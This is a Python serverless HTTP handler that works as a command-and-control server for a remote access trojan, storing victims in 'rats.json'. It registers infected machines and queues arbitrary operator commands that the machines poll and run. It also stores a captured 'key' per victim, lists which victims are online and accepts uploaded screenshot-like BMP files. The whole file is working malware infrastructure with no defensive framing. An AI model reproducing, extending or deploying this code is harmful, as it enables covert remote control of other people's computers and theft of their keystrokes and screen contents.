from http.server import BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs
import json, os, time

# In-memory хранилище (Vercel serverless — используем файл /tmp)
DB_FILE = '/tmp/rats.json'

def load_db():
    try:
        if os.path.exists(DB_FILE):
            with open(DB_FILE) as f: return json.load(f)
    except: pass
    return {}

def save_db(db):
    with open(DB_FILE, 'w') as f: json.dump(db, f)

class handler(BaseHTTPRequestHandler):
    def log_message(self, *a): pass

    def send_cors(self):
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_cors()
        self.end_headers()

    def do_GET(self):
        p = urlparse(self.path)
        q = parse_qs(p.query)
        db = load_db()

        path = p.path.replace('/api', '', 1)

        if path == '/reg':
            name = q.get('name', [''])[0]
            if name:
                if name not in db:
                    db[name] = {'cmds': [], 'key': '', 'last_seen': ''}
                db[name]['last_seen'] = str(int(time.time()))
                save_db(db)
                self.reply(200, 'ok')
            else: self.reply(400, 'no name')

        elif path == '/poll':
            name = q.get('name', [''])[0]
            if name in db:
                db[name]['last_seen'] = str(int(time.time()))
                cmds = db[name].get('cmds', [])
                db[name]['cmds'] = []
                save_db(db)
                self.reply(200, json.dumps(cmds))
            else: self.reply(200, '[]')

        elif path == '/cmd':
            name = q.get('name', [''])[0]
            cmd  = q.get('cmd',  [''])[0]
            if name in db:
                db[name]['cmds'].append(cmd)
                save_db(db)
                self.reply(200, 'ok')
            else: self.reply(404, 'not found')

        elif path == '/key':
            name = q.get('name', [''])[0]
            key  = q.get('key',  [''])[0]
            if name in db:
                db[name]['key'] = key
                save_db(db)
            self.reply(200, 'ok')

        elif path == '/list':
            result = {}
            now = int(time.time())
            for n, d in db.items():
                last = int(d.get('last_seen', 0) or 0)
                result[n] = {
                    'last_seen': str(last),
                    'key': d.get('key', ''),
                    'online': (now - last) < 10
                }
            self.reply(200, json.dumps(result))

        elif path == '/ping':
            self.reply(200, 'pong')

        else: self.reply(404, 'not found')

    def do_POST(self):
        p = urlparse(self.path)
        q = parse_qs(p.query)
        path = p.path.replace('/api', '', 1)

        if path == '/upload_sk':
            name = q.get('name', [''])[0]
            length = int(self.headers.get('Content-Length', 0))
            data = self.rfile.read(length)
            sk_path = f'/tmp/sk_{name}.bmp'
            with open(sk_path, 'wb') as f: f.write(data)
            self.reply(200, 'ok')
        else:
            self.reply(404, 'not found')

    def reply(self, code, body):
        b = body.encode() if isinstance(body, str) else body
        self.send_response(code)
        self.send_cors()
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', len(b))
        self.end_headers()
        self.wfile.write(b)
